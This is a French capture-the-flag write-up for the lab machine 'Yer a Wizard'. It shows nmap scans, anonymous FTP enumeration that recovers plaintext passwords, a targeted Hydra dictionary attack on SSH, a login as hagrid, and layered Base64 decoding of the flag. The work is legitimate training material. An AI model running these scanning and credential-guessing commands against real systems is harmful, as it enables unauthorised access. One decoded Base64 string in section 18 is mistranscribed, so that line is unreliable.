# Rapport de pénétration — Yer a Wizard

## 1. Informations générales

| Élément                 | Valeur               |
| ----------------------- | -------------------- |
| Challenge               | **Yer a Wizard**     |
| Difficulté              | **Easy**             |
| Score                   | **995**              |
| Cible finale            | `10.10.0.15`         |
| Ancienne cible observée | `10.10.0.39`         |
| Services concernés      | FTP / SSH            |
| Objectif                | Trouver `user.txt`   |
| Résultat                | **Challenge résolu** |

### Énoncé

> Yer a wizard harry! Come with me to hogwarts
> Here we search for the "user.txt"

L'objectif était de compromettre la machine cible et de retrouver le fichier `user.txt`.

---

# 2. Méthodologie

La méthodologie suivie a été la suivante :

1. Reconnaissance réseau avec Nmap.
2. Identification des services accessibles.
3. Vérification des méthodes d'authentification SSH.
4. Identification d'un accès FTP anonyme.
5. Énumération du contenu du serveur FTP.
6. Découverte de fichiers cachés.
7. Récupération de deux mots de passe.
8. Identification du compte SSH grâce à une attaque par dictionnaire ciblée.
9. Connexion SSH avec le compte compromis.
10. Énumération du répertoire personnel.
11. Recherche du fichier `user.txt`.
12. Identification de données encodées en Base64.
13. Décodage successif des différentes couches Base64.
14. Récupération du flag final.

La chaîne d'attaque complète peut être résumée ainsi :

```text
Nmap
  ↓
FTP anonyme
  ↓
.hidden
  ↓
Mot de passe : Il0veTheMalefoys
  ↓
...
  ↓
.reallyHidden
  ↓
Mot de passe : IAlreadySaidTooMuch
  ↓
Hydra
  ↓
hagrid : IAlreadySaidTooMuch
  ↓
SSH
  ↓
/home/hagrid/user.txt
  ↓
Base64
  ↓
Base64
  ↓
Base64
  ↓
Flag
```

---

# 3. Reconnaissance réseau

La première étape consistait à identifier les ports et services exposés par la cible.

### Commande

```bash
nmap -sC -sV 10.10.0.15
```

### Sortie

```text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-14 13:59 CEST
Nmap scan report for 10.10.0.15
Host is up (0.0058s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to 10.8.0.193
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed.
Nmap done: 1 IP address (1 host up) scanned in 10.73 seconds
```

### Analyse

Deux services TCP sont accessibles :

```text
21/tcp → FTP → vsftpd 3.0.5
22/tcp → SSH → OpenSSH 10.0p2
```

Le résultat le plus intéressant est :

```text
ftp-anon: Anonymous FTP login allowed
```

Cela indique que le serveur FTP accepte une connexion sans compte utilisateur connu.

Le FTP constitue donc le premier vecteur d'énumération.

---

# 4. Vérification de l'authentification SSH

Les méthodes d'authentification disponibles sur SSH ont ensuite été vérifiées.

### Commande

```bash
nmap -p22 --script ssh-auth-methods 10.10.0.15
```

### Sortie

```text
Starting Nmap 7.93 ( https://nmap.org ) at 2026-09-14 14:01 CEST
Nmap scan report for 10.10.0.15
Host is up (0.0040s latency).

PORT   STATE SERVICE
22/tcp open  ssh
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|_    password

Nmap done: 1 IP address (1 host up) scanned in 0.48 seconds
```

### Analyse

Le service SSH accepte notamment :

```text
password
```

Une authentification par mot de passe est donc possible.

Il faut alors identifier :

* un nom d'utilisateur valide ;
* un mot de passe associé.

---

# 5. Accès FTP anonyme

Le FTP acceptant les connexions anonymes, une connexion a été effectuée.

### Commande

```bash
ftp 10.10.0.15
```

Identifiant :

```text
anonymous
```

Le serveur accepte la connexion :

```text
230 Login successful.
```

Une énumération du contenu a ensuite été réalisée.

### Commande FTP

```ftp
ls -la
```

### Résultat

```text
drwxr-xr-x    1 1000     1000         4096 Jul 23 13:42 .
drwxr-xr-x    1 1000     1000         4096 Jul 23 13:42 ..
drwxr-xr-x    1 1000     1000         4096 Jul 23 13:42 ...
-rw-r--r--    1 1000     1000           81 Jul 23 13:42 .hidden
```

Deux éléments sont particulièrement intéressants :

```text
...
.hidden
```

Le fichier `.hidden` est caché et le répertoire `...` possède un nom inhabituel.

---

# 6. Récupération de `.hidden`

Le fichier `.hidden` a été téléchargé depuis le serveur FTP.

### Commande FTP

```ftp
get .hidden
```

Le type du fichier a ensuite été vérifié.

### Commande

```bash
file .hidden
```

### Résultat

```text
.hidden: ASCII text
```

Le contenu a été affiché :

```bash
cat .hidden
```

### Résultat

```text
I swear that my password is Il0veTheMalefoys, trust me, I'm Hagrid, I never lie!
```

### Analyse

Le fichier révèle explicitement le mot de passe :

```text
Il0veTheMalefoys
```

Il contient également la référence :

```text
I'm Hagrid
```

Cette information fournit une première piste vers le nom d'utilisateur `hagrid`.

À ce stade :

```text
Utilisateur potentiel : hagrid
Mot de passe découvert : Il0veTheMalefoys
```

La combinaison n'est cependant pas encore confirmée.

---

# 7. Énumération du répertoire `...`

Le répertoire inhabituel nommé `...` a ensuite été exploré.

### Commandes FTP

```ftp
cd ...
ls -la
```

### Résultat

```text
drwxr-xr-x    1 1000     1000         4096 Jul 23 13:42 .
drwxr-xr-x    1 1000     1000         4096 Jul 23 13:42 ..
-rw-r--r--    1 1000     1000           41 Jul 23 13:42 .reallyHidden
```

Un second fichier caché est donc découvert :

```text
.reallyHidden
```

---

# 8. Récupération de `.reallyHidden`

Le fichier a été téléchargé puis analysé.

### Commandes

```bash
file .reallyHidden
cat .reallyHidden
xxd .reallyHidden
```

### Résultat de `file`

```text
.reallyHidden: ASCII text
```

### Résultat de `cat`

```text
FINE! My password is IAlreadySaidTooMuch
```

### Résultat de `xxd`

```text
00000000: 4649 4e45 2120 4d79 2070 6173 7377 6f72  FINE! My passwor
00000010: 6420 6973 2049 416c 7265 6164 7953 6169  d is IAlreadySai
00000020: 6454 6f6f 4d75 6368 0a                   dTooMuch.
```

### Analyse

Le deuxième mot de passe découvert est :

```text
IAlreadySaidTooMuch
```

Deux mots de passe sont maintenant connus :

```text
Il0veTheMalefoys
IAlreadySaidTooMuch
```

La référence à Hagrid permet également de préparer l'hypothèse :

```text
hagrid
```

Cependant, la combinaison exacte utilisateur/mot de passe reste à confirmer.

---

# 9. Première tentative avec `hagrid`

Une première tentative SSH a été effectuée avec le compte supposé `hagrid`.

### Ancienne cible

Lors d'une ancienne instance du challenge, une tentative avait été effectuée vers :

```bash
ssh hagrid@10.10.0.39
```

Cette tentative avait retourné :

```text
Permission denied, please try again.
```

Cette adresse correspondait à une ancienne instance de la machine.

Lors de la nouvelle instance utilisée pour résoudre le challenge, la cible était :

```text
10.10.0.15
```

Il fallait donc tester les informations découvertes sur cette nouvelle cible.

---

# 10. Identification du compte avec Hydra

Deux mots de passe avaient été récupérés :

```text
Il0veTheMalefoys
IAlreadySaidTooMuch
```

Le service SSH acceptait l'authentification par mot de passe.

Une liste ciblée de noms d'utilisateurs inspirés de l'univers Harry Potter a donc été préparée.

### Exemple de `users.txt`

```text
harry
hagrid
ron
hermione
dumbledore
draco
malfoy
sirius
snape
neville
albus
hogwarts
```

### `passwords.txt`

```text
Il0veTheMalefoys
IAlreadySaidTooMuch
```

Une attaque par dictionnaire ciblée a ensuite été réalisée avec Hydra.

### Commande

```bash
hydra -L users.txt -P passwords.txt ssh://10.10.0.15
```

### Résultat important

```text
[22][ssh] host: 10.10.0.15   login: hagrid   password: IAlreadySaidTooMuch
```

Hydra confirme donc le couple :

```text
Username: hagrid
Password: IAlreadySaidTooMuch
```

### Analyse

Le mot de passe trouvé dans :

```text
.../.reallyHidden
```

est bien celui du compte SSH `hagrid`.

La combinaison valide est donc :

```text
hagrid : IAlreadySaidTooMuch
```

Il s'agit d'une attaque par dictionnaire ciblée utilisant les informations précédemment obtenues, et non d'un bruteforce exhaustif.

---

# 11. Problèmes rencontrés avec Hydra

Hydra utilisait initialement plusieurs tâches parallèles.

Le serveur SSH a commencé à limiter les connexions :

```text
[WARNING] Many SSH configurations limit the number of parallel tasks
[ERROR] all children were disabled due too many connection errors
```

Malgré ces erreurs, Hydra avait déjà identifié une combinaison valide :

```text
0 of 1 target successfully completed, 1 valid password found
```

Le résultat important reste donc :

```text
hagrid : IAlreadySaidTooMuch
```

---

# 12. Connexion SSH

Une tentative de connexion immédiate a d'abord rencontré un refus temporaire :

```text
kex_exchange_identification: Connection closed by remote host
Connection closed by 10.10.0.15 port 22
```

Le serveur SSH refusait temporairement les nouvelles connexions, probablement à la suite du nombre de connexions générées pendant l'utilisation d'Hydra.

Après attente, une nouvelle tentative a fonctionné.

### Commande

```bash
ssh hagrid@10.10.0.15
```

### Mot de passe

```text
IAlreadySaidTooMuch
```

La connexion SSH est alors établie avec succès.

---

# 13. Vérification du compte compromis

Une fois connecté, l'identité et les privilèges du compte ont été vérifiés.

### Commandes

```bash
whoami
id
pwd
ls -la
```

### Résultat

```text
hagrid
uid=1000(hagrid) gid=1000(hagrid) groups=1000(hagrid)
/home/hagrid
```

Le compte compromis est donc bien :

```text
hagrid
```

Son répertoire personnel est :

```text
/home/hagrid
```

---

# 14. Énumération du répertoire personnel

Le contenu du répertoire personnel était :

```text
total 48
drwxr-xr-x 1 hagrid hagrid     4096 Aug 27 09:43 .
drwxr-xr-x 1 root   root       4096 Aug 27 09:43 ..
-rw-r--r-- 1 hagrid hagrid      220 May  9 11:07 .bash_logout
-rw-r--r-- 1 hagrid hagrid     3526 May  9 11:07 .bashrc
-rw-r--r-- 1 hagrid hagrid      807 May  9 11:07 .profile
drwxr-xr-x 1 hagrid headmaster 4096 Aug 27 09:43 .ssh
drwxr-xr-x 1 hagrid hagrid     4096 Jul 23 13:42 hut
---------- 1 hagrid hagrid     2097 Jul 23 13:42 riddle.txt
-rw-r--r-- 1 hagrid hagrid       97 Jul 23 13:42 user.txt
```

Plusieurs éléments sont présents :

```text
.ssh/
hut/
riddle.txt
user.txt
```

Le fichier `user.txt` est directement présent dans le répertoire personnel.

---

# 15. Recherche de `user.txt`

Une recherche globale a été effectuée afin de localiser précisément le fichier.

### Commande

```bash
find / -type f -name "user.txt" 2>/dev/null
```

### Résultat

```text
/home/hagrid/user.txt
```

Le fichier recherché se trouve donc à :

```text
/home/hagrid/user.txt
```

---

# 16. Lecture de `user.txt`

Le fichier a été affiché avec :

```bash
cat user.txt
```

### Contenu

```text
VWxaQ1NtVjZRblZOTVRseVdWVTFabUpxVGpKTk1VcG1ZVWRHVjAweE9IcGlha0pXVDFWb1prNVVRa1JUZWtvNVEyYzlQUT09
```

Cette valeur ne correspond pas directement au format du flag.

Cependant, elle présente les caractéristiques d'une chaîne Base64 :

* caractères alphanumériques ;
* absence de caractères spéciaux inhabituels ;
* présence d'un padding `=`.

Une première tentative de décodage Base64 est donc effectuée.

---

# 17. Premier décodage Base64

### Commande

```bash
echo 'VWxaQ1NtVjZRblZOTVRseVdWVTFabUpxVGpKTk1VcG1ZVWRHVjAweE9IcGlha0pXVDFWb1prNVVRa1JUZWtvNVEyYzlQUT09' | base64 -d
```

### Résultat

```text
UlZCSmV6QnVNMTlyWVU1ZmJqTjJNMUpmYUdGV00xOHpiakJWT1VoZk5UQkRTeko5Q2c9PQ==
```

Le résultat est lui-même une chaîne Base64.

Cela indique que le contenu a été encodé plusieurs fois.

---

# 18. Deuxième décodage Base64

Le résultat précédent est à nouveau décodé :

```bash
echo 'UlZCSmV6QnVNMTlyWVU1ZmJqTjJNMUpmYUdGV00xOHpiakJWT1VoZk5UQkRTeko5Q2c9PQ==' | base64 -d
```

### Résultat

```text
RVPJezBuM19rYU5fbjN2M1JfaGFWM18zbjBVOUhfNTBDSzJ9Cg==
```

Cette nouvelle valeur possède encore la structure d'une chaîne Base64.

---

# 19. Troisième décodage Base64

Le troisième décodage est effectué :

```bash
echo 'RVBJezBuM19rYU5fbjN2M1JfaGFWM18zbjBVOUhfNTBDSzJ9Cg==' | base64 -d
```

### Résultat

```text
EPI{0n3_kaN_n3v3R_haV3_3n0U9H_50CK2}
```

Le résultat correspond directement au format attendu d'un flag Epitech.

---

# 20. Automatisation du décodage

Pour éviter de répéter manuellement les commandes Base64, un script Python a également été utilisé afin de décoder automatiquement les différentes couches.

### Script

```bash
python3 - <<'PY'
import base64

x = "VWxaQ1NtVjZRblZOTVRseVdWVTFabUpxVGpKTk1VcG1ZVWRHVjAweE9IcGlha0pXVDFWb1prNVVRa1JUZWtvNVEyYzlQUT09"

for i in range(20):
    try:
        x = base64.b64decode(x).decode()
        print(f"[+] Couche {i+1}: {x}")
    except Exception:
        print(f"[!] Arrêt à la couche {i+1}")
        break
PY
```

### Sortie

```text
[+] Couche 1: UlZCSmV6QnVNMTlyWVU1ZmJqTjJNMUpmYUdGV00xOHpiakJWT1VoZk5UQkRTeko5Q2c9PQ==
[+] Couche 2: RVBJezBuM19rYU5fbjN2M1JfaGFWM18zbjBVOUhfNTBDSzJ9Cg==
[+] Couche 3: EPI{0n3_kaN_n3v3R_haV3_3n0U9H_50CK2}
[!] Arrêt à la couche 4
```

Le script confirme donc trois couches de Base64 avant d'obtenir le flag.

---

# 21. Flag final

Le flag récupéré est :

```text
EPI{0n3_kaN_n3v3R_haV3_3n0U9H_50CK2}
```

---

# 22. Identifiants et secrets récupérés

## Identifiants confirmés

| Utilisateur | Mot de passe          | Origine                     | Utilisation       |
| ----------- | --------------------- | --------------------------- | ----------------- |
| `anonymous` | aucun                 | FTP                         | Accès FTP anonyme |
| `hagrid`    | `IAlreadySaidTooMuch` | `.../.reallyHidden` + Hydra | Connexion SSH     |

## Mot de passe supplémentaire découvert

Le fichier `.hidden` contenait également :

```text
Il0veTheMalefoys
```

Le fichier indique :

```text
I swear that my password is Il0veTheMalefoys, trust me, I'm Hagrid, I never lie!
```

Cependant, la combinaison qui a été confirmée par Hydra est :

```text
hagrid : IAlreadySaidTooMuch
```

Le mot de passe `Il0veTheMalefoys` constitue donc une information récupérée durant l'énumération, mais n'est pas le mot de passe SSH final utilisé.

---

# 23. Fichiers découverts

## FTP

```text
.hidden
.../
└── .reallyHidden
```

## SSH — `/home/hagrid`

```text
/home/hagrid/
├── .bash_logout
├── .bashrc
├── .profile
├── .ssh/
├── hut/
├── riddle.txt
└── user.txt
```

---

# 24. Techniques utilisées

## Reconnaissance

* Scan TCP avec Nmap.
* Détection des versions des services.
* Identification de FTP et SSH.
* Identification des méthodes d'authentification SSH.

## Énumération

* Connexion FTP anonyme.
* Utilisation de `ls -la` pour découvrir les fichiers cachés.
* Exploration du répertoire inhabituel `...`.
* Analyse des fichiers récupérés.

## Exploitation

* Récupération de mots de passe depuis les fichiers FTP.
* Création d'une liste d'utilisateurs ciblée.
* Création d'une liste de mots de passe ciblée.
* Attaque par dictionnaire SSH avec Hydra.
* Connexion SSH avec le compte `hagrid`.

## Post-exploitation

* Vérification de l'identité avec `whoami`.
* Vérification des groupes et UID/GID avec `id`.
* Énumération du home avec `ls -la`.
* Recherche de `user.txt` avec `find`.

## Cryptographie / Encodage

Aucune cryptographie n'a été cassée.

Les données étaient simplement encodées plusieurs fois en **Base64**.

La chaîne finale a nécessité :

```text
Base64 → Base64 → Base64 → Flag
```

---

# 25. Outils utilisés

| Outil      | Utilisation                                             |
| ---------- | ------------------------------------------------------- |
| `nmap`     | Reconnaissance réseau et détection des services         |
| `ftp`      | Connexion au serveur FTP et énumération                 |
| `file`     | Identification du type des fichiers                     |
| `cat`      | Lecture des fichiers                                    |
| `xxd`      | Analyse hexadécimale de `.reallyHidden`                 |
| `hydra`    | Recherche ciblée du couple utilisateur/mot de passe SSH |
| `ssh`      | Connexion à la machine distante                         |
| `find`     | Recherche de `user.txt`                                 |
| `base64`   | Décodage des données                                    |
| `Python 3` | Automatisation du décodage Base64                       |

---

# 26. Chaîne d'attaque complète

```text
                         ┌───────────────────┐
                         │   10.10.0.15      │
                         └─────────┬─────────┘
                                   │
                              Nmap scan
                                   │
                     ┌─────────────┴─────────────┐
                     │                           │
                  FTP : 21                   SSH : 22
                     │                           │
              Anonymous login                password
                     │                           │
                  ls -la
                     │
             ┌───────┴────────┐
             │                │
          .hidden             ...
             │                │
             │         .reallyHidden
             │                │
             ↓                ↓
    Il0veTheMalefoys   IAlreadySaidTooMuch
             │                │
             └───────┬────────┘
                     │
             Liste utilisateurs
                     │
                     ↓
                   Hydra
                     │
                     ↓
       hagrid : IAlreadySaidTooMuch
                     │
                     ↓
                  SSH login
                     │
                     ↓
             /home/hagrid
                     │
                     ↓
             /home/hagrid/user.txt
                     │
                     ↓
                  Base64
                     │
                     ↓
                  Base64
                     │
                     ↓
                  Base64
                     │
                     ↓
 EPI{0n3_kaN_n3v3R_haV3_3n0U9H_50CK2}
```

---

# 27. Chronologie détaillée

```text
[1] Scan de la cible
        ↓
[2] Découverte de FTP/21 et SSH/22
        ↓
[3] Nmap confirme FTP anonyme
        ↓
[4] Connexion FTP avec anonymous
        ↓
[5] ls -la
        ↓
[6] Découverte de .hidden et ...
        ↓
[7] Lecture de .hidden
        ↓
[8] Découverte de Il0veTheMalefoys + référence à Hagrid
        ↓
[9] cd ...
        ↓
[10] Découverte de .reallyHidden
        ↓
[11] Lecture de .reallyHidden
        ↓
[12] Découverte de IAlreadySaidTooMuch
        ↓
[13] Préparation d'une liste ciblée d'utilisateurs
        ↓
[14] Hydra contre SSH
        ↓
[15] hagrid : IAlreadySaidTooMuch
        ↓
[16] Connexion SSH
        ↓
[17] whoami / id / pwd / ls -la
        ↓
[18] Découverte de user.txt
        ↓
[19] cat user.txt
        ↓
[20] Identification de Base64
        ↓
[21] Décodage couche 1
        ↓
[22] Décodage couche 2
        ↓
[23] Décodage couche 3
        ↓
[24] FLAG
```

---

# 28. Conclusion

Le challenge **Yer a Wizard** a été résolu en exploitant principalement l'accès FTP anonyme et les informations laissées dans des fichiers cachés.

Le scan Nmap a d'abord permis d'identifier deux services accessibles :

```text
21/tcp → FTP
22/tcp → SSH
```

L'accès FTP anonyme a permis de découvrir :

```text
.hidden
.../.reallyHidden
```

Le premier fichier révélait :

```text
Il0veTheMalefoys
```

ainsi qu'une référence à Hagrid.

Le second révélait :

```text
IAlreadySaidTooMuch
```

Une attaque par dictionnaire ciblée avec Hydra a ensuite confirmé le compte SSH :

```text
hagrid : IAlreadySaidTooMuch
```

La connexion SSH a permis d'accéder à :

```text
/home/hagrid/user.txt
```

Le contenu de `user.txt` était encodé trois fois en Base64.

Après trois décodages successifs, le flag final a été obtenu :

```text
EPI{0n3_kaN_n3v3R_haV3_3n0U9H_50CK2}
```

**Challenge Yer a Wizard : résolu.**
